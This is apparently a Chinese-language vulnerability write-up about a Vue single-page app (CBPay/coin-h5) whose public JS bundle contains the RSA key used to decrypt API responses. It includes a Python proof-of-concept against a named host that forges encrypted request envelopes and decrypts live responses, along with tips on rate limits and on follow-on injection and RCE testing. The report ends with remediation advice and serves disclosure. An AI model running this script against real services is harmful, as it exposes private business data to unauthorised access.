## 结论

CBPay / coin-h5 这类 Vue3+Vite SPA 把 **API 响应解密私钥**与**请求加密公钥**一起打进公开主 bundle。
所谓"接口加密"只是客户端混淆层：任何人下载 JS 即可离线构造合法信封、解密服务端全部响应。
真正的访问控制只剩服务端 Bearer token / Basic 客户端凭据。→ info-expose / medium（单纯泄露密钥本身不越权，但让后续所有接口测试成本归零）。

## 前置条件

- 目标 443 可达，静态资源匿名可读（不需要账号 / Cookie / token）
- Python3 + pycryptodome + requests
- 请求间隔 ≥5s（服务端有 QPS 限流）

## 信封格式（逆向所得）

```
POST /api/<随机UUID>  HTTP/2
encrypt-key: base64( RSA-512-PKCS1v15( base64(AES-128 密钥) ) )
reqid: <同一个 UUID>
Content-Type: application/json

body = base64( AES-128-ECB-PKCS7( JSON ) )
JSON = {"method","path","data","contentType","params","timestamp","uid","platform","deviceId","token","reqid","requestId"}
```

响应：`base64( 若干段 128 字节 RSA-1024 密文 )`，>128 字节的消息按块拆分逐段加密。

## 复现脚本

```python
#!/usr/bin/env python3
# python3 cbp_call.py /auth/policy/getPolicyByType/4
import base64, json, os, sys, time, uuid
from urllib.parse import unquote

import requests
from Crypto.Cipher import AES, PKCS1_v1_5
from Crypto.PublicKey import RSA
from Crypto.Util.Padding import pad, unpad

HOST = "https://h2.cbu5.com"

# --- 从 index-<hash>.js 里 grep 出来的三样东西 ---
PUB_B64  = "MFwwDQYJKoZIhvcNAQEBBQADSwAwSAJBAKoR8mX0..."   # 请求加密公钥(512-bit)
PRIV_B64 = "MIICdgIBADANBgkqhkiG9w0BAQEFAASCAmAwggJc..."   # 响应解密私钥(1024-bit PKCS8)
BASIC    = "<REDACTED>"   # base64(app:pwd)，登录 /auth/oauth/token 时作 Authorization: Basic

PUB  = RSA.import_key(base64.b64decode(PUB_B64))
PRIV = RSA.import_key(base64.b64decode(PRIV_B64))


def envelope(path, data=None, token="", uid="recon", method="GET"):
    aes_key = os.urandom(16)
    reqid = str(uuid.uuid4())
    payload = {
        "method": method, "path": path, "data": data,
        "contentType": "application/json", "params": None,
        "timestamp": int(time.time() * 1000), "uid": uid,
        "platform": "h5", "deviceId": "", "token": token,
        "reqid": reqid, "requestId": reqid,
    }
    cipher = AES.new(aes_key, AES.MODE_ECB)
    body = base64.b64encode(cipher.encrypt(pad(json.dumps(payload).encode(), 16))).decode()
    ek = base64.b64encode(PKCS1_v1_5.new(PUB).encrypt(base64.b64encode(aes_key))).decode()
    return reqid, ek, body


def decrypt_resp(resp_body: str) -> str:
    raw = base64.b64decode(resp_body)
    out, k = b"", PKCS1_v1_5.new(PRIV)
    for i in range(0, len(raw), 128):
        out += k.decrypt(raw[i:i + 128], b"")
    return unquote(out.decode("utf-8", "replace"))


def call(path, data=None, token=""):
    reqid, ek, body = envelope(path, data, token)
    url = f"{HOST}/api/{reqid}"
    r = requests.post(url, data=body, verify=False, timeout=20, headers={
        "encrypt-key": ek, "reqid": reqid,
        "Content-Type": "application/json",
        "User-Agent": "Mozilla/5.0",
    })
    print("HTTP", r.status_code, len(r.text), "B")
    print(decrypt_resp(r.text))


if __name__ == "__main__":
    call(sys.argv[1], token=os.environ.get("BEARER", ""))
    time.sleep(5)   # 防"访问频率超限"
```

## 判据

- 成立：`HTTP 200` + 用 bundle 私钥能解出 `{"code":200,"data":{...}}` 的真实业务数据 →
  证明私钥即线上响应密钥、信封可任意离线复现。
- 参照物（说明"加密≠鉴权"）：
  - 不经信封、直接 `GET /api/<真实path>` → `500 {"code":599,"message":"网络不佳，请切换网络或下载最新版本【<备用域名>】"}`（诱饵页，不是真的业务错误）
  - 经信封但业务接口无 Bearer → `401`
- 所以真实门是 `Authorization: Bearer <token>`，加密层可直接绕过。

## 常见失败原因

1. bundle 名/哈希变了：一定从 `/index.html` 重新取 `<script src>`，不要复用旧文件名。
2. 只解第一段：响应 >128B 必须逐段解密再拼接，否则报填充错误。
3. 忘记 `unquote`：明文常被 URL-encode 一次（`%3Cp%3E` 这类）。
4. 解密出乱码/空：公钥私钥取混（公钥 `MFww` 开头用于 encrypt-key，私钥 `MIIC` 开头用于解密）。
5. 频率超限：`{"message":"访问频率超限，请稍后再试"}` → 提高间隔到 5–7s 以上。
6. path 写错：内部 path 已剥掉模块前缀，但提取接口清单时混淆前缀是路由的一部分，两者别混。

## 影响与延伸

- 全部 API 请求/响应可任意重放与改写 → 后续 SQL 注入 / 越权 / RCE 测试不再有加密门槛。
- 同一份 bundle 还常带 Basic 客户端凭据、备用域名、内部接口清单，属附带泄露。
- 修复建议：密钥不应下发前端（改为后端会话密钥协商），并确认所有业务接口强制鉴权——加密从不等于鉴权。